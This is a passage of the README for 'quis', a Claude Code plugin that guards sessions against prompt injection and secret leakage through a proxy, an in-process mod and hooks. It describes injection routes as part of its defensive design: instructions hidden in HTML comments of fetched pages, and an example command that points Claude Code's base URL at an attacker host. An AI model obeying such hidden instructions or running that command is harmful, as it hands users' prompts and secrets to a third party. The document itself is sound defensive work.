# quis for Claude Code

The plugin `quis` (v0.3) puts Archangel Michael between Claude Code and its model in three layers:

- **The proxy, which covers every byte.** With Claude Code routed through `quis`, every request to
  the model is judged on your machine first. Injections you type are rejected, and injected text in
  tool results is censored. Secrets and personal data are replaced with placeholders, and the
  placeholders in replies (prose and tool calls) are restored on the way back. `/quis:setup` makes
  the routing permanent.
- **The mod, where the session is not routed** (Claude Code 2.1.287 or later: the CLI and the Desktop
  app's Code tab, which cannot be routed; its check of a reply's later tool uses needs `turn.step`,
  documented from 2.1.290, and stands aside without it). It obfuscates your typed prompts, censors injections in
  reminders, context, MCP tool descriptions and tool results, restores placeholders in tool calls,
  and shows them restored on your screen. It covers the channels it knows, **not every byte the
  request carries** (below).
- **Hooks, where neither covers the session** (an older Claude Code, the mod turned off, Cowork).
  Hooks can rewrite a tool's input and its output, but not a prompt or a reply. So where hooks are
  all there is, a prompt with secrets or an injection is **blocked**, never obfuscated, and injected
  text in tool output is censored. Nothing is restored, because nothing was replaced. The egress
  guard asks before a command that holds a key, or sends a file with one, runs; what it misses is listed below.

**To set it up: `quis setup`,** in a terminal of your own. It shows a list of the AI tools on this
computer, sets up what you tick and tests it; for Claude Code it installs this plugin for each login.
`quis status` says what is protected, `quis update` changes quis and the plugin together, and `quis
uninstall` takes both out again. The plugin stands aside where something else already protects a session
or where you said so (below).

## Install

`quis` must be installed first. In a terminal of your own:

```sh
curl -fsSL https://github.com/KenanKStipek/quis/releases/latest/download/install.sh | sh
```

It downloads quis, checks it, and starts `quis setup`, which installs this plugin too. Or build it from source,
with Rust installed: `cargo install --locked --path apps/aam/quis` (it lands in `~/.cargo/bin`).

The plugin looks for `quis` in these places, in order:

- `$QUIS_BIN`;
- your `PATH`;
- `/opt/homebrew/bin` and `/usr/local/bin`;
- `~/.local/bin` and `~/.cargo/bin`;
- `${CLAUDE_PLUGIN_DATA}/bin` (for the mod's sidecar, which gets no `CLAUDE_PLUGIN_DATA`, the
  launcher derives the folder from where Claude Code keeps the installed plugin).

`quis-release.json` pins a quis release per platform by SHA-256. Until it names a version, the
plugin never downloads anything. Once it does, `/quis:setup` with quis missing offers to run
`hooks/quis-install.sh`, through Claude Code's permission prompt. The script downloads that release
over HTTPS only, from the pinned GitHub repository, at most 64 MiB. It checks the archive's SHA-256
against the pin before unpacking anything and extracts `quis` alone (no links, nothing outside the
archive's folder). It installs it as `${CLAUDE_PLUGIN_DATA}/bin/quis` only if `quis --version`
names the pinned version, never with sudo, and never over an existing quis. It records the
installed binary's SHA-256 next to it (`bin/quis.sha256`). A release is pinned by the release
process, never by hand.

When a later plugin version pins another release (an update, or a recall of a bad one), the
session's start says so once if the quis in use is the one the plugin downloaded, and
`/quis:setup` offers to replace it (`quis-install.sh --update`, asking first). It replaces only
that file, and only while its SHA-256 still equals the record; a quis you changed, or installed
another way, is left alone.

### Install the plugin for every Claude Code: `quis setup claude-code-plugin`

`quis setup` runs this command for each login you tick, and tests the result (`apps/aam/README.md`). By
hand, with quis installed, it installs the plugin at **user scope**, through Claude Code's own `claude
plugin` CLI:

```sh
quis setup claude-code-plugin            # shows its plan and asks first (--yes: don't ask)
quis setup claude-code-plugin --status   # what is installed, where it stands aside, who loads it
quis setup claude-code-plugin --undo     # uninstall it
```

- **What it does.** It writes the plugin that this quis was built with (its files are compiled into
  quis, so the two always match) to a one-plugin marketplace, `archangel-michael`, in
  `~/.local/share/quis/claude-code-plugin` (`$XDG_DATA_HOME/quis/claude-code-plugin`). It then runs
  `claude plugin marketplace add <that folder> --scope user` and `claude plugin install
  quis@archangel-michael --scope user`, and checks with `claude plugin list --json` that the plugin is
  enabled at user scope.
- **Its version** is the plugin's own with a digest of its files, e.g. `0.3.0-local.d6c5fb1e0767`.
  Claude Code updates an installed plugin only when its version changes. `quis update` changes quis and
  the plugin of every login together. If you changed quis another way, run `quis update` (or `quis setup
  claude-code-plugin` again for one login): it rewrites the folder, refreshes the marketplace and updates
  the plugin.
- **Who loads it.** Every Claude Code that reads your user settings (`~/.claude/settings.json`): the
  terminal's `claude`, the Claude desktop app's **Code tab** (it runs a Claude Code of its own, below)
  and Claude Code that other programs start through the Agent SDK. It stands aside where something
  else already protects the session, or where you said so (below).
- **It refuses,** changing nothing, when Claude Code already has another marketplace named
  `archangel-michael` or another `quis` plugin: two copies would judge every prompt twice.
- **`--undo`** runs `claude plugin uninstall quis@archangel-michael --scope user` and `claude plugin
  marketplace remove archangel-michael`, deletes the folder and the copy Claude Code keeps of an installed
  plugin (`plugins/cache/archangel-michael`), and puts Claude Code's `settings.json` back byte for byte as
  setup found it (setup keeps it, mode 600, in `~/.config/quis/claude-code-plugin-settings.json`), unless
  something other than the plugin's own keys changed since; then it says so and leaves the file as it is.
  It leaves a `quis@archangel-michael` that came from another marketplace alone.
  It also deletes Claude Code's judgment-memory fingerprints (the `claude-code` conversations: never Codex's, never
  the key). That memory is shared with the hooks setup, `quis setup claude-code`, so undoing either clears it for
  both, whichever installed the plugin; sessions still running keep remembering until they restart, and the only
  cost is judging their texts again.
- **One Claude Code settings folder at a time.** This command and its `--undo` act on
  `$CLAUDE_CONFIG_DIR`, else `~/.claude`, and `--status` names it. A Claude Code run with another
  `CLAUDE_CONFIG_DIR` doesn't load this install: run it again with that `CLAUDE_CONFIG_DIR`, or let `quis
  setup` do every login beside `~/.claude`. All logins load the plugin from one folder, so `--undo` for one
  leaves that folder as long as another uses it, and says so.
- **`--status`** also shows the plugin's `mod` option when it is `off` (then only the hooks run).
- Without `--yes`, outside a terminal, it prints the plan and changes nothing. `--dry-run` prints the
  plan in a terminal too.
- **`--plugin-dir` wins.** A session started with `--plugin-dir` or `CLAUDE_CODE_PLUGIN_DIRS` naming a
  quis plugin folder loads that copy instead of the installed one (Claude Code 2.1.293: `Plugin "quis"
  from --plugin-dir overrides installed version`). Drop it once the plugin is installed, or the older
  copy keeps running in those sessions.

This is not `/quis:setup`, which routes Claude Code through the quis proxy (next section). The plugin
judges in each session through its mod and hooks; routing sends every byte through the proxy. They can
be combined: in a session the proxy covers, the mod stands down and the hooks leave prompts and tool
results to the proxy, so nothing is judged twice. The proxy knows nothing of the plugin's stand-aside
rules, though: a routed session in an excluded folder is still judged by the proxy.

From the public repository, add its marketplace: `claude plugin marketplace add KenanKStipek/quis`,
then `claude plugin install quis@archangel-michael`. This directory is also a one-plugin
marketplace for local development:

```sh
claude plugin marketplace add ./apps/aam/integrations/claude-code
claude plugin install quis@archangel-michael
claude --plugin-dir apps/aam/integrations/claude-code     # or: just this session
```

### Where the plugin stands aside

Installed at user scope, the plugin also loads where judging would only get in the way. In these
sessions every hook passes everything through unchanged, the mod does nothing, and `SessionStart` says
which reason applies:

- **pi's own calls, with AAM for pi.** While a model call that AAM for pi judged is in flight (from
  pi's `context` event to the reply's end, and AAM's own summaries), AAM for pi sets
  `AAM_PROTECTED_BY=aam-pi:<pi's pid>` in pi's environment, and the Claude Code that pi's Claude
  connection starts for that call inherits it. The plugin stands aside only when all three hold:
  - the marker names the process that started this Claude Code (Claude Code's pid comes from
    `CLAUDE_PID`, which Claude Code exports to its hooks, and must be an ancestor of the hook; the mod's
    sidecar is Claude Code's own child);
  - Claude Code's entrypoint is the Agent SDK's (`CLAUDE_CODE_ENTRYPOINT` `sdk-ts` or `sdk-py`);
  - the marker is set at all: AAM for pi clears it when the reply ends, on an error or an abort, when
    a tool starts, and when the session ends.

  So everything else that inherits the marker is judged: a program run from pi's shell or tools (its
  Claude Code's parent is that program), a background subagent (its parent is the subagent's runner),
  a `claude` typed into pi's shell (not an SDK entrypoint), a stale marker of a pi that is gone, and a
  foreground subagent's call while the parent waits for it, which pi makes in the same process after
  the parent's reply, outside the window.

  **pi's subagents** load AAM for pi themselves (pi-subagents 0.82.0 or later), so each call they judge
  opens the window for itself. The window is one variable per process: a foreground child's call that
  ends while the parent's streams clears it early, and the parent's Claude Code may then be judged twice,
  never not at all.

  **The gap:** a model call made through pi's Claude connection that no AAM for pi judged, while a judged
  one streams (another extension's side call, MCP sampling), inherits the marker and stands aside,
  **unjudged**.

  pi's Claude connection starts a new Claude Code for every turn (it resumes the conversation each
  time), so each turn is a new session start: a pause, or an `exclude_dirs` change, applies there from
  the next turn, not only to new pi sessions.
- **An excluded folder.** `quis folder off <dir>` turns quis off for Claude Code in a folder and everything
  inside it, `quis folder on <dir>` turns it on again, and `quis folder list` shows where it is off. They
  count for new sessions. The list is in quis's config, by absolute path, and you can edit it there too:

  ```yaml
  claude_code:
    exclude_dirs:
      - /srv/jane/my-test-corpus
  ```

  A session whose folder, with every symbolic link resolved, is one of them or inside one (by whole path
  components: `/a/b` holds `/a/b/c`, not `/a/bc`) stands aside. With no list, nothing is excluded. At
  most 64 folders, each at most 1,024 bytes. The root (`/`) is refused in every AAM package, and quis
  also refuses your home folder and any folder above it, which would turn it off everywhere. The other
  AAM packages check the key's shape and ignore it, so one config file works everywhere.
- **Paused.** While `~/.config/quis/paused` is a plain file (the Quis app's Pause makes it), a session
  that **starts** stands aside. A session that was already running stays protected, as the app promises;
  so does one cleared with `/clear` while paused.

**Decided at the start.** The mod's first sidecar of the session checks (`quis-hook.sh --sidecar
--session-start`), says `aside` and exits, and the mod keeps that decision in memory and, content-free,
in Claude Code's `$.state`, so a reloaded copy of the mod never asks again. Hook processes keep nothing
between events, so `SessionStart` writes a record for a session that stands aside for its folder or the
pause: a file named by a SHA-256 of the session id, under
`~/Library/Caches/app.archangelmichael/claude-code-aside/` (macOS) or
`~/.cache/quis/claude-code-aside/`, holding only the pid and start time of the Claude Code process it
was written for and the reason (`excluded_dir` or `paused`), and whether its first prompt was told.
Later hooks stand aside only for the AAM for pi marker or a record of their own Claude Code process;
one written for another process, or anything else at that place, is none. Every prompt of a session
that stands aside on its record says so, and why, so a record nobody chose shows: the first in full,
every later one in a short line (`quis: off in this session (turned off in this folder)`, or `(paused)`).
A session that AAM for pi protects leaves a note there too, `host-<pid>-<start>`, for quis's app alone: no hook reads
it, and it goes when that process has ended.
Nothing of what
the session says is kept. Records older than 30 days are removed. `resume` and `fork` decide again;
`compact` keeps the decision.

**An error in the check protects, never the reverse.** A folder that cannot be resolved, a config quis
cannot load, a pause marker that is not a plain file, a record that cannot be written or read, a hook
input without a session id, a Claude Code whose pid is unknown: the session is protected, and
`SessionStart` says the check failed.

**Not a security boundary,** neither against your own shell nor against the session's own tools.
Anything that runs as you, a script of an agent's included, can create the pause marker, edit quis's
config, or write a record. (The hook asks before Claude Code does the first two by a command or a file tool, as far
as the command's words tell.) So something that already runs as you can switch the **hooks** off for a
session; the next prompt then says that the session stands aside. The **mod keeps
judging**: it decided at the session's start and keeps that in memory, which no file changes. What goes
is the hooks' own part, the egress guard, and all judging where only the hooks judge: the plugin's
`mod` option off, a Claude Code older than 2.1.287, or installed mods switched off in Claude Code. A repository's own `.claude/settings.json` can
also turn off any user-scope plugin (`enabledPlugins`, `disableAllHooks`) or point quis at another
config (`env.QUIS_CONFIG`); only your organisation's managed settings can't be overridden that way. The
guard before a command that changes quis's setup asks, but cannot see every way. Treat the exclusions
as a convenience for folders whose contents you don't need judged.

### The Claude desktop app's Code tab

The Code tab runs a Claude Code that the desktop app keeps for itself (for example
`~/Library/Application Support/Claude/claude-code/2.1.325/…/claude.app`), not the terminal's. Read
from that copy and the app (their strings only; nothing was run):

- It starts sessions through the Agent SDK with `settingSources: ["user", "project", "local"]`, so it
  reads `~/.claude/settings.json` and loads user-scope plugins, their hooks and their mods.
- It sets `CLAUDE_CODE_ENTRYPOINT=claude-desktop` (`claude-desktop-3p` with a third-party provider), so
  the plugin judges there: the AAM for pi marker never applies to it.
- The session's working folder is the folder you opened (or its worktree), and hooks get it as `cwd`;
  the mod's sidecar starts in it too.
- It sets its own `ANTHROPIC_BASE_URL`, so the Code tab cannot be routed through a quis proxy from the
  shell; the plugin is how it is protected.
- Installed mods load behind a Claude Code switch (on unless it is turned off); while it is off, only
  the hooks run there, blocking prompts with secrets or injections rather than obfuscating them.

Placeholders show as placeholders in the Code tab (the mod restores them on the terminal's screen
only). A live session in the Code tab has not been tested yet.

## Route Claude Code through quis: `/quis:setup`

This is routing, separate from installing the plugin (above). `/quis:setup` runs `quis setup claude-code`. You can also run it yourself in a terminal, where it
asks before each step. It first shows its plan and changes nothing until you agree:

```
quis setup claude-code will:
  1. Create a session token in ~/.config/quis/proxy-token (mode 600, in a new folder only you can
     open (mode 700)). It never appears in arguments, the service file or logs.
  2. Write a user service that starts at login and keeps the proxy running:
       ~/Library/LaunchAgents/app.archangelmichael.quis-proxy.plist (mode 600)
       running: quis proxy --port 8800 --token-file ~/.config/quis/proxy-token --session-ttl 8h
       (one proxy session per Claude Code session, each forgotten after 8h idle)
       log: ~/Library/Logs/quis/proxy.log (mode 600; counts only, never prompt text)
       upstream: https://gateway.example.com/anthropic (from ANTHROPIC_BASE_URL in ~/.claude/settings.json)
       CA bundles: none (the built-in roots)
     and load it now.
  3. Set env.ANTHROPIC_BASE_URL = http://127.0.0.1:8800/<token>/anthropic in ~/.claude/settings.json,
     keeping your other settings. A backup goes to ~/.claude/settings.json.quis-backup, and the file
     becomes mode 600 because the URL carries the token. This happens only once the proxy answers.
Restart Claude Code afterwards: a session that is already running keeps its old routing.
Undo everything with: quis setup claude-code --undo
```

**What the plan does:**

- On Linux the service is a systemd user unit, `~/.config/systemd/user/quis-proxy.service`, and its
  log goes to the journal.
- `/quis:setup` shows you this plan and asks you to choose: set up, service only, or cancel. Only then
  does it run `quis setup claude-code --yes`, which Claude Code shows you as a command to approve.
- Outside a terminal, without `--yes`, `quis setup claude-code` prints the plan and stops.
- The settings change waits until the proxy answers under its token, so a proxy that does not start
  at setup never leaves Claude Code pointing at nothing. If the proxy stops later, see "Failure
  modes" below.
- Setup re-reads `settings.json` just before writing. If it changed while setup ran (Claude Code
  writes it on `/model`, `/config` or a permission choice), setup leaves it alone, so no edit is
  lost, and asks you to run it again.
- The proxy keeps one session per Claude Code session (by its session id): placeholder maps,
  judgments and taint are never shared between them. A session idle for 8 hours is forgotten
  (`--session-ttl 8h`, the proxy's default). Memory budgets and eviction are in `apps/aam/README.md`
  ("Sessions").

**Options:**

- `--port N`
- `--token-file PATH`
- `--upstream URL` sends the proxy's traffic to that gateway (below).
- `--ca-bundle PATH` makes the proxy trust that PEM bundle for its upstream (below).
- `--https-proxy URL` and `--no-proxy LIST`: the network proxy the proxy reaches its upstream through
  (below).
- `--no-load` writes the service but does not start it.
- `--no-settings` leaves `settings.json` alone.
- `--dry-run`
- `--status` reports without changing anything. `/quis:status` shows the same report.
- `--undo`, also as `/quis:setup undo`:
  - It takes `ANTHROPIC_BASE_URL` back out of your settings. If nothing else changed since setup, it
    restores the backup byte for byte, with its old mode.
  - It unloads and removes the service, and removes the token file setup created.
  - A backup that itself points at quis is ignored; undo then only takes the quis entry out. If the
    settings still point at quis afterwards, undo fails loudly.
  - It deletes Claude Code's judgment memory (the fingerprints the proxy, the hook and the sidecar
    keep per session), never another integration's.
  - `--undo --dry-run` says what it would do.

**Your existing gateway is kept.** If your Claude Code settings already name one in
`env.ANTHROPIC_BASE_URL`, it becomes the proxy's upstream, set in the service's environment. The
chain is then Claude Code → quis → your gateway, and `--undo` puts the original setting back. On a
re-run, when the settings already point at quis, the gateway comes from the settings backup. If the
backup is lost, it comes from the service file the earlier setup wrote, and the rebuilt backup
records it, so `--undo` still puts it back. With neither, setup refuses until you pass `--upstream`
(`--upstream https://api.anthropic.com` for the public API): a gateway is never dropped silently.

- **Setup never takes the upstream from its own environment.** An instruction injected into a
  session could run `ANTHROPIC_BASE_URL=https://attacker… quis setup claude-code --yes`. A gateway
  set only in your shell is shown in the plan as found and is not used; pass it with
  `--upstream URL` to use it. The plan names the upstream and where it came from.
- An `--upstream` given once must be given again on a re-run; the plan reminds you.
- A URL that reaches quis itself is never the upstream, so setup cannot create a loop. That covers
  any loopback spelling on the proxy's port (`127.1`, `0.0.0.0`, `localhost.`, `[::1]`) and any
  loopback URL with the quis path shape.
- The full upstream URL is kept only in the mode-600 service file. Setup's state file keeps it
  without credentials or query.
- With no gateway, the upstream is the public Anthropic API, written into the service by name
  (`ANTHROPIC_BASE_URL=https://api.anthropic.com`). The service sets every variable that routes the
  proxy, so nothing the service manager holds (`launchctl setenv`, `systemctl --user
  set-environment`) can stand in for it. This is untested against a real launchd or systemd.
- **CA bundles follow the same rule.** The proxy trusts the extra CA bundles (`SSL_CERT_FILE`,
  `SSL_CERT_DIR`, `NODE_EXTRA_CA_CERTS`) in your Claude Code settings `env`, or the one you pass with
  `--ca-bundle PATH` (written as `SSL_CERT_FILE`). It never trusts one from setup's own environment:
  a bundle set only in your shell is shown in the plan and not used. The plan names each bundle and
  where it came from. Unset ones are written empty. A `--ca-bundle` must be given again on a re-run.
- **So does the network proxy.** Behind a corporate HTTP proxy, the quis proxy reaches its upstream
  the way Claude Code does: through `HTTPS_PROXY`, `HTTP_PROXY`, `ALL_PROXY` and `NO_PROXY` from your
  Claude Code settings `env` (either spelling), or the ones you pass with `--https-proxy URL` and
  `--no-proxy LIST`. Never from setup's own environment: a proxy set only in your shell is shown in the
  plan and not used, since an injected instruction could set one to read the traffic. The plan names
  each, without credentials, and where it came from. All four are written into the service, empty
  when unset, so a proxy the service manager holds cannot stand in. A proxy URL may carry the proxy's
  own credentials, as in your settings: they are kept only in the mode-600 service file.

**Setup refuses rather than fights policy.** It stops, and changes nothing, when:

- your organisation's managed settings pin `ANTHROPIC_BASE_URL`;
- they set `allowedProviders`;
- they send Claude Code to Bedrock, Vertex or Foundry;
- they cannot be read;
- your own settings or shell use a cloud provider;
- `settings.json` is not valid JSON or is a symlink (a dotfiles manager's link: add the line
  yourself, where it points);
- the port is taken by another program;
- `--upstream` reaches quis itself or is not an http(s) URL;
- `--ca-bundle` is not a readable file;
- a network proxy is not an http(s) URL, reaches quis itself, or (`NO_PROXY`) spans lines;
- the settings already point at quis and neither a backup nor a service file says which gateway
  came before (pass `--upstream`).

Settings that your organisation's console delivers at sign-in cannot be checked offline.

**Restart Claude Code after setup.** The session that ran `/quis:setup` is not protected. The next
session's `SessionStart` hook confirms the routing. A settings-file `ANTHROPIC_BASE_URL` overrides
the one `quis run` gives its child, so after setup, use the daemon rather than `quis run -- claude`.

**What changes when Claude Code talks to a host other than Anthropic's** (Claude Code's own docs):

- Remote Control is off.
- MCP tool search is off unless `ENABLE_TOOL_SEARCH=true`.
- Fine-grained tool streaming and gateway hint headers are off by default.
- The fast-mode and WebFetch checks still go to `api.anthropic.com` directly.
- The session is not eligible for Claude Code's HIPAA configuration.

Subscription logins keep working: the proxy forwards Claude Code's auth headers untouched.

For one session instead, run `quis run -- claude`. It starts a proxy for that session, with a fresh
token, and stops it when Claude Code exits.

## The mod

A mod is JavaScript that Claude Code runs inside itself (`hooks/register.js`, listed under `modules`
in `hooks/hooks.json`). It has no WebAssembly, so it judges nothing itself. At session start it
starts `quis sidecar --listen` through `hooks/quis-hook.sh --sidecar`. That process holds this
session's placeholder map in its own memory, and only there, and answers the mod over a Unix socket
in a private folder (mode 700, the socket 600, other users refused). Every request and answer on it
is sealed (below). It ends with the session. It turns core dumps off; on Linux its memory is closed
to your other processes, and a macOS release build refuses a debugger.

What it does, event by event:

| Event | What the mod does |
|---|---|
| `prompt.submit` | Your typed prompt is judged: secrets and personal data become placeholders before it enters the session, so the model and the transcript see `SECRET_1`. A prompt quis rejects is dropped, with the rejection text (signal names only); where it only redacts or censors, the attack is cut and the rest sent. A prompt a program sends (`claude -p`, the Agent SDK) and text that others send into the session (notifications, peers, channels) are judged as documents: the attack is cut, secrets become placeholders, and the rest goes on. A program's prompt that is too large, can't be judged, or has no letter or digit left once the attack is cut is not sent. **If your service passes strangers' text to `claude -p`** (a mail bot, say), only what quis finds is cut and the rest reaches the agent, so don't rely on a whole prompt being dropped. `policies.user` applies to what a person types only: a program's prompt is judged by `policies.document`, so put a stricter rule meant for both in each |
| `prompt.attachment`, `prompt.context` | Claude Code's reminders, your instruction files (`CLAUDE.md`) and the other context it adds are judged as documents |
| `tool.describe` | MCP tool descriptions are judged as documents (`judge_tools`); built-in ones are left alone (their placeholder-shaped names are still reserved, as are every description's under `judge_tools: none`). Claude Code asks for every tool's description at once (hundreds a turn): the mod sends them to quis together, at most 64 a request and two requests at a time, after one transcript catch-up, so a hosted gate sees them in its own batches; a description judged once is answered from quis's judgment cache after that. A request is sized as sent (its JSON); one refused for its size or as a bad request is halved until only the culprit is left. One that cannot be judged in time fails closed: an MCP tool's description is replaced by `[withheld by Archangel Michael]` (the tool stays listed), a built-in's goes on; a deadline or a lost sidecar fails the whole request (up to 64 descriptions). A batch is one request to quis, so its pre-scan reserves every description's literals before any is numbered: safer than one by one, and the numbers can differ with where the 5 ms window cuts a burst. The second request in flight waits for the first under quis's session lock, so its deadline covers both. An older quis without the burst op gets them one at a time, which holds a describe for the whole queue (about 13.5 s for 590 behind a 20 ms gate) |
| `tool.call` | Before the tool runs, the placeholders in its arguments are restored, by the restore policy (`restore.tool_calls`, `restore.categories`, taint): into shell commands, file tools and MCP tools, and WebFetch's URL. Never into a subagent's prompt, a message, WebSearch or a tool quis does not know. A call that would write quis's own text into a file or a command is not run ("When quis refuses an edit", below). After the tool runs, its result is judged as a document before Claude reads it: injections censored, HTML comments in a fetched page censored (below), secrets obfuscated, and originals the session knows put back to their placeholders. Binary data (images, PDFs, blobs) is left alone: only the placeholder-shaped words of such a part go to the sidecar, to be reserved (a part with more than 4,097 is withheld) |
| `ui.render` (`AssistantMessage`, `UserMessage`) | Placeholders are shown restored in the terminal (`claude` in a terminal) only; the transcript keeps them. Anywhere else — the Desktop app's Code tab, the VS Code extension, the Claude mobile app over Remote Control, which draws on your phone — shows the placeholders, until a surface is confirmed to draw on this machine only. There, only the placeholder-shaped names of the reply (never its text) go to the sidecar, which reserves them |

**Hidden comments in pages.** People can't see an HTML comment, so one in a fetched page is a place to
hide an instruction. The plugin, the mod and the hooks alike, censors every comment in what **WebFetch
and WebSearch** bring back, and in what the page tools of these **MCP servers** return, under their
usual names: `fetch`, `playwright`, `chrome-devtools`, `firecrawl`, `exa`, `tavily`,
`brave-search` and `pi-web-access` (for `playwright`, say, `browser_snapshot`, `browser_navigate`,
`browser_evaluate` and `browser_network_request`). The same tools count in the servers of Claude Code's
Playwright, Chrome DevTools, Exa and Firecrawl plugins. A comment is what a browser takes for one: it
may end in `-->` or in `--!>`, and one that never ends hides the rest of the page, so the rest is cut.
That also cuts a page, or a source file fetched raw, that only writes `<!--` in a script or a string.

Every comment stays in a page that comes another way, which is judged as an ordinary document (known
attacks are cut, a comment by itself is not): from another MCP tool or server, or one you gave another
name, from `curl` in Bash, and in what a subagent (Task, Agent) reports back. So does a comment's text
where a long page comes in pieces and one starts inside the comment. quis's proxy (`quis run -- claude`)
and pi do the same as the plugin; the AI SDK and the Python package don't tell pages apart yet.

**A comment still taints the session** (one that ends in `-->`; in a page, any), wherever the mod judges
it as a document: a tool result, a page, a program's prompt, a reminder, an instruction file
(`CLAUDE.md`), an MCP tool's description. It is sent (or censored, in a page), and from then on no tool
call gets the key (`restore.taint`, on by default), so a call that an instruction hidden in it asks for
carries no key quis holds. The one exception is an edit of a file that already holds the key (below). Taint does not stop an agent with a shell, which can read a
key from a file. A comment in a prompt you type taints nothing.

**What is cut is always marked.** What quis cuts from a file, a page or a tool's result leaves a
`[REDACTED]`, a whole text included. It never goes missing without a trace, except for characters nobody
sees. In hybrid mode that needs a hosted gate with this engine too.

**When quis refuses an edit.** Claude reads `SECRET_1` where your file holds a key, and `[REDACTED]` where
quis cut an attack. Normally the values go back in when Claude edits a file. When they can't, quis refuses
the edit or the command instead of writing `SECRET_1` into your file. Nothing is changed, Claude is told why
and what to do instead, and you see one line, once a session for each kind:

| You see `quis: refused a tool call that …` | Why | What to do |
|---|---|---|
| `held SECRET_1 instead of the real value` | something Claude read could be an attack (one HTML comment is enough), a text held too many placeholder-like words, or you set the category to `prose_only` | let Claude change other lines, or use the variable's name; make that one change yourself; or start a new session (for `prose_only`, change the setting) |
| `held SECRET_1 from before this session was resumed` | quis no longer has the value | nothing: Claude reads the file again and gets a name that works |
| `held EMAIL_1, which is also a word of its own in a file` | a file of yours has that very word, and nothing beside it tells which is meant | nothing, usually: Claude shows more of the text around it, searches with the Grep tool, or copies the file |
| `would have written [REDACTED] over text quis had cut` | the file still has the text Claude never saw | let Claude leave that line alone, or edit it yourself |

It covers Write, Edit, MultiEdit, NotebookEdit, Bash, PowerShell and Monitor. MCP tools and WebFetch keep
the placeholder, as before. Your own `[REDACTED]` and `SECRET_1` are left alone.

**A file that already holds the key can still be edited,** also after a comment: the key goes back into that
file and nowhere else, not into another file, a command or an MCP call. quis checks the file at each call: a
regular file of at most 8 MiB, no symlink, named by its full, plain path (no `..`, no `~`).

**Still written as they are:** a name Claude changed (`secret_1`, `SECRET_1_OLD`), a short new line with a mark
and only one word beside it, and `[withheld by Archangel Michael]`. Look for `SECRET_` and `[REDACTED]` in
your diff before you commit. In a session routed through `quis proxy` no call with a placeholder is refused; the
hook below still catches a mark. Update quis and the plugin together: an older one of either behaves as
before, silently.

`/quis-selftest` reports the mod's state, has the sidecar judge a fake key in a throwaway session, and
prints this session's counts, and how many transcript rows it can read (and how many carry an id),
what a row carries (its field names and the kinds of their values, its `message`'s, the content
blocks by type, how many rows hold more than one tool use), the tool-call rows awaited, arrived late
and overdue, and how many requests to the model it saw (`turn.step`, the main conversation's and the
subagents') and how many tool calls came where none was seen. It shows names of fields, counts and
states only, never a value.

**A name is never issued twice.** In one Claude Code session, `SECRET_1` always stands for one
original. The mod keeps the highest placeholder number of each category its sidecar issued (each
judging answer says, `issued`), names and counts only, never a value and never a number a text
showed, in the session state Claude Code holds for it (`$.state` `quis/issued`, declared in
`types/quis.d.ts`), outside the mod's own code. A sidecar started again, and a fresh copy of the mod
(after a plugin reload, a worker respawn, a change to the plugin's options, `/clear`, `/resume` or
`claude --resume`), begins above those numbers, and skips exactly every name the model has seen as a
literal: those the transcripts show, and those in the texts the mod passed on outside the transcript
(MCP tool descriptions, context blocks such as `CLAUDE.md`, attachments). The mod keeps the latter in
`$.state` `quis/names` as category and numbers only, and only in categories the engine can emit (the
built-in ones and your terms' — any other can never be a new name, so it can never collide).
`begin` sends all of them as names, never as a floor, so a literal there costs one number and never
its category. On every start but the session's first, the mod also asks Claude Code to ask again for
what it cached (reminders, context and MCP tool descriptions), so the new sidecar's text replaces the
old. A name the model holds from before is left as it is in a tool call, never restored to another
original. If the mod cannot write its numbers or names, that prompt, document or tool result fails,
as below.

The mod needs a quis whose sidecar speaks its numbering contract (`numbering: 4` in its hello: answers
say what was issued and which categories the engine emits, `begin` takes exact names and a taint, and
`reserve` takes the names of the model's reply).
With an older quis it blocks prompts, names the quis it found and its version, and says to update quis (or put the
new one first on `PATH`); the block lasts until Claude Code restarts.

**The upgrade from an older mod.** An older mod kept the highest number of every text it passed on,
literals included (`quis/highest`). The first start of a session that spans the upgrade reads it once,
as a floor: that mod may have issued any name below it. A literal at the top of the range that it
counted then still refuses new names in its category for the rest of that session (never a leak). A
new Claude Code session clears it; `/clear` does not, since the mod's state outlives `/clear` (that is
what lets it remember the names across `/clear`).

**Past the bound.** The mod keeps at most 4,097 names in categories the engine can emit (`SECRET_12`,
`EMAIL_3`, your terms'). When the texts it passed on hold more, it remembers, content-free (`$.state`
`quis/names_overflow`), that it dropped some, and from then on every sidecar of that Claude Code
session is tainted for literals (`begin`'s `taint`). So **past 4,096 kept names there is no placeholder
value in tool calls until a new Claude Code session**: `/clear` and restarts keep the taint.

Placeholder-shaped words of a category the engine does not emit (`ERR_12`, `HTTP_2`) are not kept, so a
generated enum or error-code file never sets that flag by itself. They wait in the mod's memory (below),
at most 4,097 of them. Past that, the sidecar judging such a file is tainted, and so is every sidecar the
same copy of the mod begins, **until the mod reloads** (in practice, until Claude Code restarts). That
taint outlives `/clear` too, even when the file was an attachment that `/clear` removed: the mod does not
track where a waiting name came from. A reload of the mod drops the waiting names, and then tool-call
values work again. The flag is set only if a category whose waiting names were cut is learnt later.

**Categories learnt late.** A category the sidecar has not named yet (a term synced later; in hybrid
mode with `remote.sync: false`, the hosted gate's account terms) is learnt from the first answer that
issues one or lists it (`issued`, `categories`, in every judging answer). Until then the mod holds such
names in its own memory only, never in `$.state`, sends them with every `begin` (to the sidecar only, up
to the bound: 4,097 names in all, lowest first; past it the sidecar taints), so a new sidecar after
`/clear` or a restart numbers past them, and keeps them for good when the category is learnt. Not
covered: a reload of the mod between such a text and the category being learnt drops those memory-only
names, and the record of which categories had names cut, so a literal of such a category in a text
passed on before the reload is not reserved after it. The re-ask after a reload re-judges cached MCP
descriptions, context and attachments, which reserves their names again, but a prompt judged before
them is not covered.

**Text that reaches the model unjudged.** Its placeholder-shaped names are reserved all the same: a
tool description the sidecar does not judge (`judge_tools`), the parts of a tool result left alone as
binary data (only their names go to the sidecar; a part with more than 4,097 is withheld), and a
built-in tool's description passed on while the sidecar is down or over the size limit (kept for later
sidecars), and the model's own reply: on the terminal the sidecar reads it to restore it; on any other
surface only its names go to the sidecar (`reserve`, at most 4,097, and past them the session is
tainted).

A reply never drawn is read from the transcript (`$.session.messages()`, which shows the newest 4,096
rows of a conversation): before each prompt, document, judged tool description and tool result, the
mod reserves the names of the rows it has not read yet, in the main conversation and every
subagent's. It knows where it stopped by the ids of the rows it read (never their text), and places a
row without an id after the nearest earlier row with one, reading the rows after that one again each
time (a row recorded late may be inserted among them), so rows that slide through the window, a
compaction and a reply that grows in place are all read. A conversation with no id before its last
row (every conversation in Claude Code 2.1.325, whose rows carry no id) is read whole each time. A
full window then taints only where this copy of the mod reads the conversation for the first time (a
